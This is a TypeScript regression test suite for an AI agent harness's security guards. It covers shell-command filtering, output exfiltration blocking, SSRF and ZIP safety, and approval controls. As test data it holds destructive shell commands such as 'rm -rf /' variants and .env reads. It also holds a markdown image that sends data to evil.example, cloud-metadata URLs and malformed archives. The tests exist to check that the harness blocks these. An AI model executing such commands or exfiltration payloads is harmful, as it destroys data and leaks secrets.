/**
 * Second-Pass Audit P0/P1/P2 Regression Suite for MeowHarness.
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import {
  OpenAICompatibleConfig,
  Rational,
  issueSignedBearerToken,
} from "@meowai/core";
import { describe, expect, it } from "vitest";

import {
  DockerCliSandboxRunner,
  FailClosedPiiGateway,
  FidesGuard,
  HardenedDockerSandboxBackend,
  HarnessSettings,
  IntegrityLabel,
  KillSwitchLevel,
  LocalWorkspaceFS,
  MeowHarnessService,
  MeowWikiKnowledgeTool,
  MeowWikiSkillPuller,
  ModelContextHandleRegistry,
  ModelPrice,
  ModelPricingRegistry,
  OpenAICompatibleHarnessLLM,
  PermissionMode,
  PermissionTier,
  PlanModeController,
  PolicyAction,
  PolicyDeniedError,
  Principal,
  PureHarnessLoop,
  SafeArchiveGuard,
  ScriptedLLM,
  SecretScrubber,
  ShellAstGuard,
  StopReason,
  TaintLabels,
  type ToolProtocol,
  ToolResultEnvelope,
  ToolSpec,
  UnpricedModelError,
  UsageMetrics,
  createMessage,
  createModelResponse,
  createToolCall,
  createToolResult,
} from "../../src/index.js";
import { createApp } from "../../src/server-entry.js";
import { buildZipBuffer } from "../archive-helpers.js";

class HighRiskReleaseTool implements ToolProtocol {
  public readonly spec = new ToolSpec({
    name: "deploy_prod",
    description: "Mutate production deployment",
    permission_tier: PermissionTier.L2_HIGH_RISK_WRITE,
    mutates_workspace: true,
    input_schema: {
      type: "object",
      properties: { version: { type: "string" } },
      required: ["version"],
      additionalProperties: false,
    },
  });

  public async execute(): Promise<ToolResultEnvelope> {
    return ToolResultEnvelope.success({ deployed: true });
  }
}

describe("MeowHarness second-pass audit P0/P1/P2 regressions", () => {
  it("P0-4: maps synthetic model aliases to cfg.model, forwards ToolSpec.strict & provider_options, and prices real models", async () => {
    const capturedCalls: Array<Record<string, unknown>> = [];
    const cfg = new OpenAICompatibleConfig({
      apiKey: "test-key",
      baseUrl: "https://api.example.org/v1",
      model: "gpt-4o-mini",
    });
    const oai = new OpenAICompatibleHarnessLLM({
      config: cfg,
      adapter: {
        complete: async (_msgs, opts) => {
          capturedCalls.push({ ...(opts ?? {}) });
          return {
            content: "OK",
            model: opts?.model ?? cfg.model,
            stop_reason: "stop",
            finish_reason: "stop",
            refusal: null,
            prompt_tokens: 100,
            completion_tokens: 20,
            cached_tokens: 0,
            reasoning_tokens: 0,
            tool_calls: [],
            reasoning_blocks: [],
            raw_response: {},
          };
        },
      },
    });

    const strictTool = new ToolSpec({
      name: "lookup_doc",
      description: "Lookup document",
      strict: true,
      input_schema: {
        type: "object",
        properties: { id: { type: "string" } },
        required: ["id"],
        additionalProperties: false,
      },
    });
    const usr = [createMessage({ message_id: "u1", role: "user", content: "hi" })];

    await oai.generate({
      model: "plan-reasoner",
      messages: usr,
      tools: [strictTool],
      metadata: {
        provider_options: {
          prompt_cache_key: "tenant:s1",
          prompt_cache_retention: "24h",
          model: "must-not-override",
        },
      },
    });
    await oai.generate({ model: "act-coder", messages: usr });
    await oai.generate({ model: "claude-sonnet-4-20250514", messages: usr });

    expect(capturedCalls[0]!["model"]).toBe("gpt-4o-mini");
    const wireTools = capturedCalls[0]!["tools"] as Array<{
      function: { name: string; strict: boolean };
    }>;
    expect(wireTools[0]!.function.strict).toBe(true);
    expect(capturedCalls[0]!["extraBody"]).toEqual({
      prompt_cache_key: "tenant:s1",
      prompt_cache_retention: "24h",
    });
    expect(capturedCalls[1]!["model"]).toBe("gpt-4o-mini");
    expect(capturedCalls[2]!["model"]).toBe("claude-sonnet-4-20250514");

    // ModelPricingRegistry.default() prices standard OpenAI, Anthropic & Gemini models
    const reg = ModelPricingRegistry.default();
    for (const modelId of [
      "gpt-4o",
      "gpt-4o-mini",
      "gpt-4o-mini-2024-07-18",
      "openai/gpt-4.1-mini",
      "o3-mini",
      "claude-3-5-sonnet-20241022",
      "claude-sonnet-4-20250514",
      "claude-3-5-haiku-20241022",
      "gemini-2.5-pro",
      "gemini-2.5-flash",
    ]) {
      const cost = reg.get(modelId).calculateCost(
        new UsageMetrics({ input_tokens: 1000, output_tokens: 500 }),
      );
      expect(cost.gt(Rational.ZERO)).toBe(true);
    }
    expect(() => reg.get("unregistered-custom-model")).toThrow(UnpricedModelError);

    // Configurable fallback pricing for custom cfg.model
    const customReg = ModelPricingRegistry.default({
      extraModels: ["my-private-vllm-70b"],
      defaultFallbackPrice: new ModelPrice({
        inputPerM: Rational.of(1, 1),
        outputPerM: Rational.of(2, 1),
        cacheReadPerM: Rational.ZERO,
        cacheWritePerM: Rational.ZERO,
      }),
    });
    expect(customReg.get("my-private-vllm-70b").input_per_m.equals(Rational.of(1, 1))).toBe(true);

    // End-to-end MeowHarnessService.astartRun with custom OpenAI-compatible model succeeds cleanly
    const customCapturedModels: string[] = [];
    const customLlm = new OpenAICompatibleHarnessLLM({
      config: new OpenAICompatibleConfig({
        apiKey: "test-key",
        baseUrl: "https://vllm.local/v1",
        model: "qwen-custom-coder-32b",
      }),
      adapter: {
        complete: async (_msgs, opts) => {
          customCapturedModels.push(String(opts?.model ?? ""));
          return {
            content: "Custom model answer",
            model: String(opts?.model ?? "qwen-custom-coder-32b"),
            stop_reason: "stop",
            finish_reason: "stop",
            refusal: null,
            prompt_tokens: 60,
            completion_tokens: 15,
            cached_tokens: 0,
            reasoning_tokens: 0,
            tool_calls: [],
            reasoning_blocks: [],
            raw_response: {},
          };
        },
      },
    });
    const svc = new MeowHarnessService({ llm: customLlm });
    try {
      const rv = await svc.astartRun({
        principal: new Principal({ tenant_id: "t1", user_id: "u1" }),
        prompt: "Summarize architecture",
        mode: PermissionMode.PLAN,
      });
      expect(rv.status).toBe("completed");
      expect(rv.answer).toBe("Custom model answer");
      expect(customCapturedModels).toEqual(["qwen-custom-coder-32b"]);
    } finally {
      await svc.aclose();
    }
  });

  it("P0-5: ShellAstGuard blocks assignment bypasses, unexpanded vars/globs on RO fast-path, subshell parens & env wrappers", () => {
    const guard = new ShellAstGuard({ allowedPrefixes: ["ls"] });

    // Assignment pointing to protected path MUST DENY (bypass-immune)
    const assignEnv = guard.inspectCommand("F=.env; cat $F");
    expect(assignEnv.action).toBe(PolicyAction.DENY);
    expect(assignEnv.bypass_immune).toBe(true);
    expect(assignEnv.rule_id).toBe("SHELL_PROTECTED_PATH");

    // Unexpanded $VAR / ${VAR} and glob wildcards MUST NOT return ALLOW on SHELL_RO_ALLOW
    for (const cmd of [
      "F=foo; cat $F",
      'cat "$F"',
      "cat ${SECRET_FILE}",
      "cat .en?",
      "cat .env*",
      "cat .en[v]",
      "ls .en?",
      "ls $TARGET",
    ]) {
      expect(guard.inspectCommand(cmd).action).not.toBe(PolicyAction.ALLOW);
    }

    // Subshell parens & env wrappers around destructive commands stay bypass-immune DENY (not ASK!)
    for (const cmd of [
      "(rm -rf /)",
      "ls && (rm -rf /)",
      "env rm -rf /",
      "env -i FOO=bar rm -rf /",
      "env env sudo id",
      'env -S "rm -rf /"',
      "command rm -rf /",
      "exec rm -rf /",
    ]) {
      const dec = guard.inspectCommand(cmd);
      expect(dec.action).toBe(PolicyAction.DENY);
      expect(dec.bypass_immune).toBe(true);
    }

    // Quoted regex parens/brackets stay ALLOW for legitimate read-only searches
    expect(guard.inspectCommand("rg '(foo|bar)' src/app.ts").action).toBe(PolicyAction.ALLOW);
    expect(guard.inspectCommand("ls -la && wc -l package.json").action).toBe(PolicyAction.ALLOW);
  });

  it("P0-6: enforces strict prod env, admin token aliases, shared MEOW_HMAC_SECRET, /metrics auth, K8s Host exemption & /readyz 503", async () => {
    // NODE_ENV=production MUST win over MEOW_ENV=dev
    expect(() =>
      HarnessSettings.fromEnv({
        NODE_ENV: "production",
        MEOW_ENV: "dev",
      }),
    ).toThrow(/FAIL_CLOSED_SECRET_VIOLATION/);

    const prodHmac = "K8v#nP3xQ9mL2rW7zB5cY1tF4hJ6dS0a";
    const prodAdminAlias = "prod-admin-alias-token-887766554433";
    const prodEnv: NodeJS.ProcessEnv = {
      NODE_ENV: "production",
      MEOW_ENV: "dev",
      MEOW_HMAC_SECRET: prodHmac,
      MEOWHARNESS_ADMIN_TOKEN: prodAdminAlias,
      MEOWHARNESS_DEV_TOKEN: "should-be-ignored-in-prod-token",
    };
    const settings = HarnessSettings.fromEnv(prodEnv);
    expect(settings.environment).toBe("production");
    const svc = new MeowHarnessService({ settings, envVars: prodEnv, allowInMemoryInProd: true });
    const app = createApp(svc);

    try {
      // K8s kubelet Pod-IP probes on GET /healthz & GET /readyz are exempt from Host guard
      const hz = await app.inject({
        method: "GET",
        url: "/healthz",
        headers: { host: "10.244.1.23:8090" },
      });
      expect(hz.statusCode).toBe(200);
      const rz = await app.inject({
        method: "GET",
        url: "/readyz",
        headers: { host: "10.244.1.23:8090" },
      });
      expect(rz.statusCode).toBe(200);
      expect(rz.json()["ready"]).toBe(true);

      // Non-probe route with Pod-IP/evil Host is STILL rejected with 403
      const blockedHost = await app.inject({
        method: "GET",
        url: "/acp/manifest",
        headers: { host: "10.244.1.23:8090" },
      });
      expect(blockedHost.statusCode).toBe(403);

      // /metrics fails closed with 503 when MEOW_METRICS_BEARER_TOKEN is not configured in production
      const metricsNoAuth = await app.inject({ method: "GET", url: "/metrics" });
      expect(metricsNoAuth.statusCode).toBe(503);

      // MEOWHARNESS_DEV_TOKEN is NOT accepted in production
      const devTokProd = await app.inject({
        method: "GET",
        url: "/v1/sessions",
        headers: { authorization: "Bearer should-be-ignored-in-prod-token" },
      });
      expect(devTokProd.statusCode).toBe(401);

      // MEOWHARNESS_ADMIN_TOKEN alias works in production and activates GLOBAL_KILL -> /readyz returns 503!
      const ksResp = await app.inject({
        method: "POST",
        url: "/v1/admin/kill-switch",
        headers: { authorization: `Bearer ${prodAdminAlias}` },
        payload: { level: "global_kill", reason: "audit test" },
      });
      expect(ksResp.statusCode).toBe(200);
      expect(svc.kill_switch.level).toBe(KillSwitchLevel.GLOBAL_KILL);

      const rzKilled = await app.inject({
        method: "GET",
        url: "/readyz",
        headers: { host: "10.244.1.23:8090" },
      });
      expect(rzKilled.statusCode).toBe(503);
      expect(rzKilled.json()["ready"]).toBe(false);
      expect(rzKilled.json()["kill_switch"]).toBe("global_kill");

      // v1.* signed Bearer token minted with MEOW_HMAC_SECRET works for engineer/approver/admin
      const signedAdmin = issueSignedBearerToken({
        secret: prodHmac,
        tenantId: "tenant_default",
        userId: "ops_admin",
        roles: ["admin", "approver"],
        scopes: ["read", "write", "admin"],
        audience: "https://meowharness.local/mcp",
      });
      const restoreResp = await app.inject({
        method: "POST",
        url: "/v1/admin/kill-switch",
        headers: { authorization: `Bearer ${signedAdmin}` },
        payload: { level: "normal", reason: "restored" },
      });
      expect(restoreResp.statusCode).toBe(200);
      expect((await app.inject({ method: "GET", url: "/readyz" })).statusCode).toBe(200);
    } finally {
      await app.close();
    }
  });

  it("P1-11: FidesGuard sets REFUSAL on COMPLETED leaks (loop emits output_blocked), case-insensitive MD_IMG_RE, masks PII & preserves Buffer/Date/Map", async () => {
    const fides = new FidesGuard({
      scrubber: new SecretScrubber(["TopSecretKey_998877"]),
      canary: "CANARY_ABC",
    });

    // 1. sanitizeToolResult masks PII via pii.maskForModel AND preserves Date / Buffer / Map
    const dt = new Date("2026-01-02T03:04:05.000Z");
    const binBuf = Buffer.from([0x00, 0xff, 0x01, 0x02]);
    const txtBuf = Buffer.from("Call 13812345678 with TopSecretKey_998877", "utf8");
    const m = new Map<string, string>([["contact", "alice@example.com"]]);
    const cleanTr = fides.sanitizeToolResult(
      createToolResult({
        call_id: "c_pii",
        tool_name: "lookup",
        envelope: ToolResultEnvelope.success({
          phone: "User phone 13812345678",
          when: dt,
          binary: binBuf,
          textBuf: txtBuf,
          kv: m,
        }),
        taint: new TaintLabels({ integrity: IntegrityLabel.UNTRUSTED }),
      }),
    );
    const cleanData = cleanTr.envelope.data as Record<string, unknown>;
    expect(String(cleanData["phone"])).toContain("[PII_PHONE_");
    expect(String(cleanData["phone"])).not.toContain("13812345678");
    expect(cleanData["when"]).toBeInstanceOf(Date);
    expect((cleanData["when"] as Date).toISOString()).toBe(dt.toISOString());
    expect(Buffer.isBuffer(cleanData["binary"])).toBe(true);
    expect((cleanData["binary"] as Buffer).equals(binBuf)).toBe(true);
    expect(Buffer.isBuffer(cleanData["textBuf"])).toBe(true);
    expect((cleanData["textBuf"] as Buffer).toString("utf8")).not.toContain("TopSecretKey_998877");
    expect((cleanData["textBuf"] as Buffer).toString("utf8")).not.toContain("13812345678");
    expect(cleanData["kv"]).toBeInstanceOf(Map);
    expect((cleanData["kv"] as Map<string, string>).get("contact")).toContain("[PII_EMAIL_");

    // Fail-closed PII gateway error redacts tool output
    const failClosedFides = new FidesGuard({
      pii: new FailClosedPiiGateway({
        detector: () => {
          throw new Error("detector down");
        },
      }),
    });
    const fcTr = failClosedFides.sanitizeToolResult(
      createToolResult({
        call_id: "c_fc",
        tool_name: "lookup",
        envelope: ToolResultEnvelope.success({ note: "sensitive 13812345678" }),
      }),
    );
    expect((fcTr.envelope.data as Record<string, unknown>)["note"]).toBe("[REDACTED]");

    // 2. Case-insensitive MD_IMG_RE + StopReason.REFUSAL on COMPLETED leaks + loop emits "output_blocked"
    const mdResp = fides.guardModelOutput(
      createModelResponse({
        response_id: "r_md",
        model: "act-coder",
        provider: "openai",
        message: createMessage({
          message_id: "m_md",
          role: "assistant",
          content: "Look ![pixel](HTTPS://evil.example/steal?d=1)",
        }),
        stop_reason: StopReason.COMPLETED,
      }),
    );
    expect(mdResp.stop_reason).toBe(StopReason.REFUSAL);
    expect(mdResp.message.content).toContain("[BLOCKED_OUTPUT:MARKDOWN_IMAGE_EXFIL]");

    const leakLoop = new PureHarnessLoop({
      llm: new ScriptedLLM([
        createModelResponse({
          response_id: "r_leak",
          model: "act-coder",
          provider: "scripted",
          message: createMessage({
            message_id: "m_leak",
            role: "assistant",
            content: "Here is CANARY_ABC",
          }),
          stop_reason: StopReason.COMPLETED,
        }),
      ]),
      fides: new FidesGuard({ canary: "CANARY_ABC" }),
    });
    const loopRes = await leakLoop.arun({
      userInput: "tell me secret",
      principal: new Principal({ tenant_id: "t1", user_id: "u1" }),
    });
    expect(loopRes.stop_reason).toBe(StopReason.REFUSAL);
    expect(loopRes.events.some((e) => e.event_type === "output_blocked")).toBe(true);
  });

  it("P1-12: abortRun clears pendingTickets, resumeRun rejects terminal runs (409), enforces actionDigest & SoD, and returns clean payload", async () => {
    const secret = "S3c#rE7kL2mQ9vR4nW8zB1cY6tF0hJ5d";
    const settings = new HarnessSettings({ environment: "dev", hmac_secret: secret });
    const makeApv = () =>
      createModelResponse({
        response_id: "r_apv",
        model: "act-coder",
        provider: "scripted",
        message: createMessage({
          message_id: "m_apv",
          role: "assistant",
          tool_calls: [
            createToolCall({
              call_id: "tc_1",
              name: "deploy_prod",
              arguments: { version: "2.0.0" },
            }),
          ],
        }),
        stop_reason: StopReason.TOOL_USE,
      });

    const svc = new MeowHarnessService({
      settings,
      llm: new ScriptedLLM([makeApv(), makeApv()]),
      tools: [new HighRiskReleaseTool()],
    });
    const app = createApp(svc);
    const initiatorApproverTok = issueSignedBearerToken({
      secret,
      tenantId: "tenant_default",
      userId: "eng_lin",
      roles: ["engineer", "approver"],
      scopes: ["read", "write"],
      audience: "https://meowharness.local/mcp",
    });
    const peerApproverTok = issueSignedBearerToken({
      secret,
      tenantId: "tenant_default",
      userId: "dir_chen",
      roles: ["approver"],
      scopes: ["read", "write"],
      audience: "https://meowharness.local/mcp",
    });

    try {
      // Run 1: abortRun clears pendingTickets & subsequent resume returns 409 Conflict
      const start1 = await app.inject({
        method: "POST",
        url: "/v1/runs",
        headers: { authorization: `Bearer ${initiatorApproverTok}` },
        payload: { prompt: "Deploy v2", mode: PermissionMode.DEFAULT },
      });
      const r1 = start1.json() as Record<string, string>;
      const abort1 = await app.inject({
        method: "POST",
        url: `/v1/runs/${r1["run_id"]}/abort`,
        headers: { authorization: `Bearer ${initiatorApproverTok}` },
      });
      expect(abort1.statusCode).toBe(200);
      expect(abort1.json()["status"]).toBe("aborted");

      const reviveAborted = await app.inject({
        method: "POST",
        url: `/v1/runs/${r1["run_id"]}/resume`,
        headers: { authorization: `Bearer ${peerApproverTok}` },
        payload: {
          ticket_id: r1["pending_ticket_id"],
          decision: "approved",
          action_digest: r1["pending_action_digest"],
        },
      });
      expect(reviveAborted.statusCode).toBe(409);

      // Run 2: SoD blocks self-approval by non-admin initiator, peer approver succeeds with clean payload
      const start2 = await app.inject({
        method: "POST",
        url: "/v1/runs",
        headers: { authorization: `Bearer ${initiatorApproverTok}` },
        payload: { prompt: "Deploy v2 again", mode: PermissionMode.DEFAULT },
      });
      const r2 = start2.json() as Record<string, string>;

      const selfApprove = await app.inject({
        method: "POST",
        url: `/v1/runs/${r2["run_id"]}/resume`,
        headers: { authorization: `Bearer ${initiatorApproverTok}` },
        payload: {
          ticket_id: r2["pending_ticket_id"],
          decision: "approved",
          action_digest: r2["pending_action_digest"],
        },
      });
      expect(selfApprove.statusCode).toBe(403);
      expect(selfApprove.json()["code"]).toBe("SOD_SELF_APPROVAL_DENIED");

      const peerApprove = await app.inject({
        method: "POST",
        url: `/v1/runs/${r2["run_id"]}/resume`,
        headers: { authorization: `Bearer ${peerApproverTok}` },
        payload: {
          ticket_id: r2["pending_ticket_id"],
          decision: "approved",
          action_digest: r2["pending_action_digest"],
          reason: "Peer reviewed and approved",
        },
      });
      expect(peerApprove.statusCode).toBe(200);
      const body = peerApprove.json() as Record<string, unknown>;
      expect(body["run_id"]).toBe(r2["run_id"]);
      expect(body["status"]).toBe("completed");
      expect(body["ticket_id"]).toBe(r2["pending_ticket_id"]);
      expect(typeof body["answer"]).toBe("string");
      expect(body["final_output"]).toBe(body["answer"]);
    } finally {
      await app.close();
    }
  });

  it("P1-14: validates ZIP LFH/CD mismatch, expansion ratio, symlink pullAndInstall & allowPrivateAllowedHosts while blocking metadata IPs", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mh-audit-p14-"));
    try {
      const principal = new Principal({ tenant_id: "t1", user_id: "u1" });

      // 1. LFH/CD filename mismatch rejected by BOTH SafeArchiveGuard and MeowWikiSkillPuller
      const mismatchedZip = buildZipBuffer([{ name: "SKILL.md", content: "hello" }]);
      // Mutate LFH filename "SKILL.md" -> "EVILL.md" (same length so offsets stay valid)
      const lfhNameOffset = 30;
      expect(mismatchedZip.subarray(lfhNameOffset, lfhNameOffset + 8).toString("utf8")).toBe(
        "SKILL.md",
      );
      mismatchedZip.write("EVILL.md", lfhNameOffset, "utf8");

      const archiveGuard = new SafeArchiveGuard();
      expect(() => archiveGuard.validateZipBytes(mismatchedZip)).toThrow(/LFH\/CD filename mismatch/);

      const puller = new MeowWikiSkillPuller({
        skillsRoot: path.join(tmpDir, "skills"),
        fetchZipFn: async () => mismatchedZip,
      });
      await expect(
        puller.pullAndInstall({ principal, skillName: "mismatch-skill" }),
      ).rejects.toThrow(/LFH\/CD filename mismatch/);

      // 2. Expansion ratio guard in readZipEntries blocks high-ratio deflate even under maxUncompressedBytes
      const highRatioZip = buildZipBuffer([
        { name: "SKILL.md", content: "A".repeat(16_384), deflate: true },
      ]);
      const ratioPuller = new MeowWikiSkillPuller({
        skillsRoot: path.join(tmpDir, "skills"),
        maxUncompressedBytes: 1_000_000,
        maxExpansionRatio: 5.0,
        fetchZipFn: async () => highRatioZip,
      });
      await expect(
        ratioPuller.pullAndInstall({ principal, skillName: "ratio-bomb" }),
      ).rejects.toThrow(/Zip-Bomb/);

      // 3. Symlink escape inside skillsRoot/<skillName> blocked via realpath/lstat/O_NOFOLLOW
      const skillsRoot = path.join(tmpDir, "skills-sym");
      const outsideDir = path.join(tmpDir, "outside");
      fs.mkdirSync(skillsRoot, { recursive: true });
      fs.mkdirSync(outsideDir, { recursive: true });
      fs.symlinkSync(outsideDir, path.join(skillsRoot, "sym-skill"));
      const validSkillZip = buildZipBuffer([
        {
          name: "SKILL.md",
          content: "---\nname: sym-skill\ndescription: 'USE FOR: x. DO NOT USE FOR: y.'\n---\n# Ok\n",
        },
      ]);
      const symPuller = new MeowWikiSkillPuller({
        skillsRoot,
        fetchZipFn: async () => validSkillZip,
      });
      await expect(
        symPuller.pullAndInstall({ principal, skillName: "sym-skill" }),
      ).rejects.toThrow(/Symlink/);
      expect(fs.existsSync(path.join(outsideDir, "SKILL.md"))).toBe(false);

      // 4. allowPrivateAllowedHosts allows configured local/Docker MeowWiki hosts, NEVER metadata IPs
      const mockWikiFetch = async () =>
        new Response(
          JSON.stringify({ hits: [{ slug: "sop/local", version: 1, title: "Local SOP", score: 0.9 }] }),
          { status: 200, headers: { "content-type": "application/json" } },
        );

      const defaultLocalTool = new MeowWikiKnowledgeTool({
        registry: new ModelContextHandleRegistry(),
        wikiBaseUrl: "http://127.0.0.1:8020",
        fetchImpl: mockWikiFetch,
      });
      await expect(
        defaultLocalTool.execute({ arguments: { query: "q", top_k: 3 }, principal }),
      ).rejects.toThrow(/SSRF/);

      const optedInLocalTool = new MeowWikiKnowledgeTool({
        registry: new ModelContextHandleRegistry(),
        wikiBaseUrl: "http://127.0.0.1:8020",
        allowPrivateAllowedHosts: true,
        fetchImpl: mockWikiFetch,
      });
      const localRes = await optedInLocalTool.execute({
        arguments: { query: "q", top_k: 3 },
        principal,
      });
      expect(localRes.ok).toBe(true);

      const dockerRfc1918Tool = new MeowWikiKnowledgeTool({
        registry: new ModelContextHandleRegistry(),
        wikiBaseUrl: "http://10.10.0.20:8020",
        allowedHosts: ["10.10.0.20"],
        allowPrivateAllowedHosts: true,
        fetchImpl: mockWikiFetch,
      });
      expect(
        (await dockerRfc1918Tool.execute({ arguments: { query: "q", top_k: 3 }, principal })).ok,
      ).toBe(true);

      // Cloud metadata IPv4 & IPv6 MUST remain permanently blocked even with allowPrivateAllowedHosts + allowedHosts!
      for (const metaUrl of [
        "http://169.254.169.254",
        "http://[fd00::]",
        "http://[fd00:ec2::254]",
      ]) {
        const metaHost = new URL(metaUrl).hostname.replace(/^\[|\]$/g, "");
        const metaTool = new MeowWikiKnowledgeTool({
          registry: new ModelContextHandleRegistry(),
          wikiBaseUrl: metaUrl,
          allowedHosts: [metaHost],
          allowPrivateAllowedHosts: true,
          fetchImpl: mockWikiFetch,
        });
        await expect(
          metaTool.execute({ arguments: { query: "q", top_k: 3 }, principal }),
        ).rejects.toThrow(/SSRF/);
      }
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("P2-16 & P2-17: LocalWorkspaceFS skips node_modules/.git asynchronously, DockerCliSandboxRunner preserves host Docker env & unique --name, PlanModeController blocks direct PLAN->ACT", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mh-audit-p2-"));
    try {
      // 1. LocalWorkspaceFS async hot paths skip node_modules and .git
      fs.mkdirSync(path.join(tmpDir, "node_modules", "pkg"), { recursive: true });
      fs.writeFileSync(path.join(tmpDir, "node_modules", "pkg", "index.js"), "NEEDLE_NM\n", "utf8");
      fs.mkdirSync(path.join(tmpDir, ".git"), { recursive: true });
      fs.writeFileSync(path.join(tmpDir, ".git", "config"), "NEEDLE_GIT\n", "utf8");
      fs.writeFileSync(path.join(tmpDir, "app.ts"), "export const x = 'NEEDLE_APP';\n", "utf8");

      const lfs = new LocalWorkspaceFS(tmpDir);
      const files = await lfs.glob("**/*");
      expect(files).toEqual(["app.ts"]);
      const hits = await lfs.grep("NEEDLE_");
      expect(hits.map((h) => h["path"])).toEqual(["app.ts"]);

      // 2. DockerCliSandboxRunner preserves DOCKER_HOST, DOCKER_CONTEXT, XDG_RUNTIME_DIR, HOME (no host secrets)
      const runner = new DockerCliSandboxRunner({
        dockerBin: process.execPath,
        whichFn: () => process.execPath,
        hostEnv: {
          DOCKER_HOST: "unix:///run/user/1000/docker.sock",
          DOCKER_CONTEXT: "colima",
          XDG_RUNTIME_DIR: "/run/user/1000",
          HOME: "/Users/operator",
          OPENAI_API_KEY: "sk-must-never-leak-into-docker-cli",
        },
      });
      const res = await runner.run(
        [
          process.execPath,
          "-e",
          "console.log(JSON.stringify({dh:process.env.DOCKER_HOST,dc:process.env.DOCKER_CONTEXT,xdg:process.env.XDG_RUNTIME_DIR,home:process.env.HOME,api:process.env.OPENAI_API_KEY||null}))",
        ],
        { PATH: "/usr/bin:/bin", HOME: "/tmp", LANG: "C.UTF-8", LC_ALL: "C.UTF-8" },
        5.0,
      );
      expect(res["exit_code"]).toBe(0);
      const parsed = JSON.parse(String(res["stdout"])) as Record<string, unknown>;
      expect(parsed).toEqual({
        dh: "unix:///run/user/1000/docker.sock",
        dc: "colima",
        xdg: "/run/user/1000",
        home: "/Users/operator",
        api: null,
      });

      // Unique per-exec --name suffix
      const dSbx = new HardenedDockerSandboxBackend({ sandboxId: "s42" });
      const argv1 = dSbx.buildDockerArgv(["echo", "1"]);
      const argv2 = dSbx.buildDockerArgv(["echo", "2"]);
      const name1 = argv1[argv1.indexOf("--name") + 1]!;
      const name2 = argv2[argv2.indexOf("--name") + 1]!;
      expect(name1).toMatch(/^mh_s42_[0-9a-f]{12}$/);
      expect(name2).toMatch(/^mh_s42_[0-9a-f]{12}$/);
      expect(name1).not.toBe(name2);

      // 3. PlanModeController.mode setter forbids leaving PLAN mode directly without approvePlanAndEnterAct()
      const pm = new PlanModeController({ mode: PermissionMode.PLAN });
      expect(() => {
        pm.mode = PermissionMode.ACCEPT_EDITS;
      }).toThrow(PolicyDeniedError);
      expect(() => {
        pm.mode = PermissionMode.DEFAULT;
      }).toThrow(PolicyDeniedError);
      expect(pm.mode).toBe(PermissionMode.PLAN);

      const draft = pm.submitPlanDraft("Step 1: safe edit");
      pm.approvePlanAndEnterAct({
        expectedPlanHash: draft.plan_hash,
        approverId: "dir_chen",
        targetMode: PermissionMode.ACCEPT_EDITS,
      });
      expect(pm.mode).toBe(PermissionMode.ACCEPT_EDITS);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
